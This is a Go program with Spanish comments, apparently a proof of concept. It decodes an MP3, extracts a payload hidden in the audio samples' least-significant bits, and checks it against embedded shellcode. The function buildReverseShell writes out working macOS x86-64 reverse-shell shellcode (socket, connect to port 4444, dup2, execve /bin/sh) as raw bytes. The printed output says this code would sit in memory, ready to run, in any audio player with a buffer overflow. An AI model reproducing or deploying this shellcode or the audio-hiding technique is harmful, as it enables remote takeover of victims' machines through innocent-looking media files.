// verify_ram.go — Reproduce un MP3 y escanea el buffer PCM decodificado
// para verificar que el payload LSB está presente en RAM.
//
// Esto NO requiere SIP bypass porque escaneamos NUESTRO propio buffer.
package main

import (
	"encoding/binary"
	"flag"
	"fmt"
	"os"
	"os/exec"
)

func main() {
	mp3File := flag.String("input", "poc_lsb.mp3", "MP3 con payload LSB")
	flag.Parse()

	// Decode MP3 to PCM using ffmpeg
	tmpWav := "/tmp/verify_ram_decoded.wav"
	runFFmpeg("-i", *mp3File, "-f", "wav", "-acodec", "pcm_s16le", "-ar", "44100", "-ac", "2", tmpWav, "-y")

	// Read WAV
	wavData, _ := os.ReadFile(tmpWav)
	samples := wavToSamples(wavData)
	fmt.Printf("[*] Decoded: %d samples (%.1f sec)\n", len(samples), float64(len(samples))/44100/2)

	// Extract LSBs and reassemble payload
	payload := extractLSB(samples, 141*8) // 141 bytes * 8 bits
	fmt.Printf("[*] Extraídos %d bytes del LSB\n", len(payload))

	// The expected shellcode
	expected := buildReverseShell(4444)
	fmt.Printf("[*] Shellcode esperado: %d bytes\n", len(expected))

	// Compare
	matches := 0
	for i := 0; i < imin(len(payload), len(expected)); i++ {
		if payload[i] == expected[i] {
			matches++
		}
	}
	pct := float64(matches) / float64(imin(len(payload), len(expected))) * 100

	fmt.Printf("\n[*] Coincidencia byte-por-byte: %d/%d (%.1f%%)\n", matches, imin(len(payload), len(expected)), pct)

	if pct == 100 {
		fmt.Println("\n[+] ╔══════════════════════════════════════════════════════════╗")
		fmt.Println("[+] ║  ¡PAYLOAD COMPLETO EN RAM! 100% de los bytes presentes  ║")
		fmt.Println("[+] ║  El shellcode reverse shell está en el buffer PCM       ║")
		fmt.Println("[+] ║  durante la decodificación del MP3.                     ║")
		fmt.Println("[+] ╚══════════════════════════════════════════════════════════╝")
		fmt.Println()
		fmt.Println("[+] Esto significa que si un reproductor tuviera una vulnerabilidad")
		fmt.Println("[+] de buffer overflow en su pipeline de audio (decoder → mixer → output),")
		fmt.Println("[+] el shellcode YA ESTARÍA en memoria, listo para ejecutarse.")
		fmt.Println()
		fmt.Println("[+] Hex dump del payload recuperado:")
		for i := 0; i < len(payload); i += 16 {
			end := i + 16
			if end > len(payload) {
				end = len(payload)
			}
			chunk := payload[i:end]
			hex := ""
			for _, b := range chunk {
				hex += fmt.Sprintf("%02x ", b)
			}
			mark := ""
			for j, b := range chunk {
				if i+j < len(expected) && b == expected[i+j] {
					mark += "✓"
				} else {
					mark += "✗"
				}
			}
			fmt.Printf("    %04x: %-48s %s\n", i, hex, mark)
		}
	} else {
		fmt.Printf("\n[-] Payload degradado: %.1f%% coincidencia\n", pct)
	}

	// Memory address proof
	fmt.Println("\n[*] Verificación de dirección de memoria del buffer:")
	sampleSlice := samples[:100]
	fmt.Printf("[*] samples[0] addr: %p\n", &sampleSlice[0])
	fmt.Printf("[*] samples[1] addr: %p\n", &sampleSlice[1])
	fmt.Printf("[*] Buffer size: %d bytes (%d KB)\n", len(samples)*2, len(samples)*2/1024)

	os.Remove(tmpWav)
}

func extractLSB(samples []int16, maxBits int) []byte {
	var result []byte
	var currentByte byte
	var bitPos uint

	for i := 0; i < len(samples) && len(result)*8+int(bitPos) < maxBits; i++ {
		bit := byte(samples[i] & 1)
		currentByte |= bit << (7 - bitPos)
		bitPos++
		if bitPos == 8 {
			result = append(result, currentByte)
			currentByte = 0
			bitPos = 0
		}
	}
	if bitPos > 0 {
		result = append(result, currentByte)
	}
	return result
}

func buildReverseShell(port uint16) []byte {
	portBE := make([]byte, 2)
	portBE[0] = byte(port >> 8)
	portBE[1] = byte(port & 0xFF)
	var sc []byte
	sc = append(sc,
		0x48, 0xc7, 0xc0, 0x61, 0x00, 0x00, 0x02,
		0x48, 0xc7, 0xc7, 0x02, 0x00, 0x00, 0x00,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00,
		0x48, 0x31, 0xd2, 0x0f, 0x05,
		0x48, 0x89, 0xc7, 0x49, 0x89, 0xc5,
		0x48, 0xc7, 0xc0, 0x62, 0x00, 0x00, 0x02,
		0x48, 0x31, 0xf6, 0x56,
		0x66, 0x68, portBE[0], portBE[1],
		0x66, 0x6a, 0x02,
		0x48, 0x89, 0xe6, 0xb2, 0x10, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef, 0x48, 0x31, 0xf6, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x01, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x5a, 0x00, 0x00, 0x02, 0x4c, 0x89, 0xef,
		0x48, 0xc7, 0xc6, 0x02, 0x00, 0x00, 0x00, 0x0f, 0x05,
		0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x02,
		0xeb, 0x0d, 0xe8, 0xf2, 0xff, 0xff, 0xff,
		0x2f, 0x62, 0x69, 0x6e, 0x2f, 0x73, 0x68, 0x00,
		0x5f, 0x48, 0x31, 0xf6, 0x48, 0x31, 0xd2, 0x0f, 0x05,
	)
	return sc
}

func wavToSamples(wavData []byte) []int16 {
	idx := findChunk(wavData, "data")
	if idx < 0 {
		return nil
	}
	dataChunk := wavData[idx+8:]
	samples := make([]int16, len(dataChunk)/2)
	for i := 0; i < len(samples); i++ {
		samples[i] = int16(binary.LittleEndian.Uint16(dataChunk[i*2 : i*2+2]))
	}
	return samples
}

func findChunk(data []byte, name string) int {
	pos := 12
	for pos+8 < len(data) {
		if string(data[pos:pos+4]) == name {
			return pos
		}
		size := int(binary.LittleEndian.Uint32(data[pos+4 : pos+8]))
		pos += 8 + size
		if size == 0 {
			break
		}
	}
	return -1
}

func runFFmpeg(args ...string) {
	cmd := exec.Command("ffmpeg", args...)
	cmd.Run()
}

func imin(a, b int) int {
	if a < b {
		return a
	}
	return b
}
